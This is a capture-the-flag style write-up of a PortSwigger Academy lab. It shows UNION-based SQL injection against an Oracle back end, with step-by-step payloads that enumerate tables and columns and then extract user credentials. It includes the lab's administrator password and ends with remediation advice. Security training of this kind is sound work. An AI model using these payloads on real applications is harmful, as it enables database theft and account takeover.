# SQL Injection – Listing Database Contents (Oracle)

**Platform:** PortSwigger Web Security Academy  
**Category:** SQL Injection  
**Difficulty:** Practitioner  
**Database:** Oracle  
**Status:** Solved

**Official Lab:** [SQL injection attack, listing the database contents on Oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)

## 1. Lab Overview

This lab demonstrates how UNION-based SQL Injection can be used to enumerate database contents in an Oracle database.

The objective is to identify database tables, discover their columns, retrieve user credentials, and gain access to the administrator account.

## 2. Key Concepts

| Concept | Explanation |
|---|---|
| SQL Injection | Manipulating database queries through vulnerable user input. |
| UNION SELECT | Combining results from multiple SELECT statements. |
| ALL_TABLES | Oracle data dictionary view containing accessible table information. |
| ALL_TAB_COLUMNS | Oracle data dictionary view containing column metadata. |
| Enumeration | Discovering database structure and information. |
| Oracle Database | A relational database management system. |

## 3. Methodology & Enumeration

### Step 1 – Identify Database Tables

**Purpose:** Discover the names of accessible database tables.

**Payload:**

```sql
'+UNION+SELECT+table_name,NULL+FROM+all_tables--
```

**How it works:**

- `UNION SELECT` combines the original query results with injected results.
- `table_name` retrieves database table names.
- `all_tables` provides information about accessible database tables.
- `NULL` matches the second selected column.
- `--` comments out the remaining SQL statement.

**Finding:**

Identified users table:

`USERS_VYDPVF`

### Step 2 – Identify Table Columns

**Purpose:** Discover the column names inside the identified users table.

**Payload:**

```sql
'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_VYDPVF'--
```

**How it works:**

- `column_name` retrieves column names.
- `all_tab_columns` provides Oracle column metadata.
- `WHERE` filters the results for the identified table.

**Findings:**

| Column | Purpose |
|---|---|
| `EMAIL` | Stores email addresses |
| `USERNAME_SLOTEH` | Stores usernames |
| `PASSWORD_FHFBMI` | Stores passwords |

### Step 3 – Retrieve User Credentials

**Purpose:** Retrieve usernames and their corresponding passwords.

**Payload:**

```sql
'+UNION+SELECT+USERNAME_SLOTEH,PASSWORD_FHFBMI+FROM+USERS_VYDPVF--
```

**How it works:**

- `USERNAME_SLOTEH` retrieves usernames.
- `PASSWORD_FHFBMI` retrieves passwords.
- `USERS_VYDPVF` specifies the identified users table.

**Finding:**

The SQL injection successfully exposed user credentials, including the administrator account.

### Step 4 – Extract Administrator Credentials

The retrieved database records revealed the administrator's login credentials.

**Administrator Credentials:**

| Field | Retrieved Value |
|---|---|
| Username | `administrator` |
| Password | `kx4v6mmy69hk8t4uq1dl` |

These credentials were obtained directly from the database through the UNION-based SQL injection payload.

### Step 5 – Administrator Authentication

The extracted credentials were used to authenticate through the application's login page.

**Procedure:**

1. Open the application's login page.
2. Enter the username `administrator`.
3. Enter the retrieved administrator password.
4. Click the **Log in** button.
5. Verify successful authentication and lab completion.

**Result:** Administrator credentials were successfully extracted. Successful login completes the lab objective.

## 4. Enumeration Summary

| Stage | Result |
|---|---|
| Database | Oracle |
| Table identified | `USERS_VYDPVF` |
| Email column | `EMAIL` |
| Username column | `USERNAME_SLOTEH` |
| Password column | `PASSWORD_FHFBMI` |
| Administrator username | `administrator` |
| Final objective | Administrator account access |

## 5. Key Takeaways

- Oracle database metadata can be enumerated through data dictionary views.
- `ALL_TABLES` helps identify accessible database tables.
- `ALL_TAB_COLUMNS` reveals the structure of database tables.
- UNION-based SQL Injection can expose sensitive database records.
- Database enumeration can lead to unauthorized account access.
- Proper database permissions and parameterized queries are essential for preventing SQL injection.

## 6. Remediation

- Use parameterized queries and prepared statements.
- Never concatenate untrusted input directly into SQL statements.
- Apply least-privilege database permissions.
- Restrict access to sensitive database objects.
- Implement appropriate input validation and security testing.
- Avoid exposing sensitive database information through application responses.

## 7. References

- [PortSwigger – SQL Injection](https://portswigger.net/web-security/sql-injection)
- [Oracle – ALL_TABLES](https://docs.oracle.com/en/database/oracle/oracle-database/19/refrn/ALL_TABLES.html)
- [Oracle – ALL_TAB_COLUMNS](https://docs.oracle.com/en/database/oracle/oracle-database/19/refrn/ALL_TAB_COLUMNS.html)

---

*Documented as part of my Offensive Security Knowledge Base.*
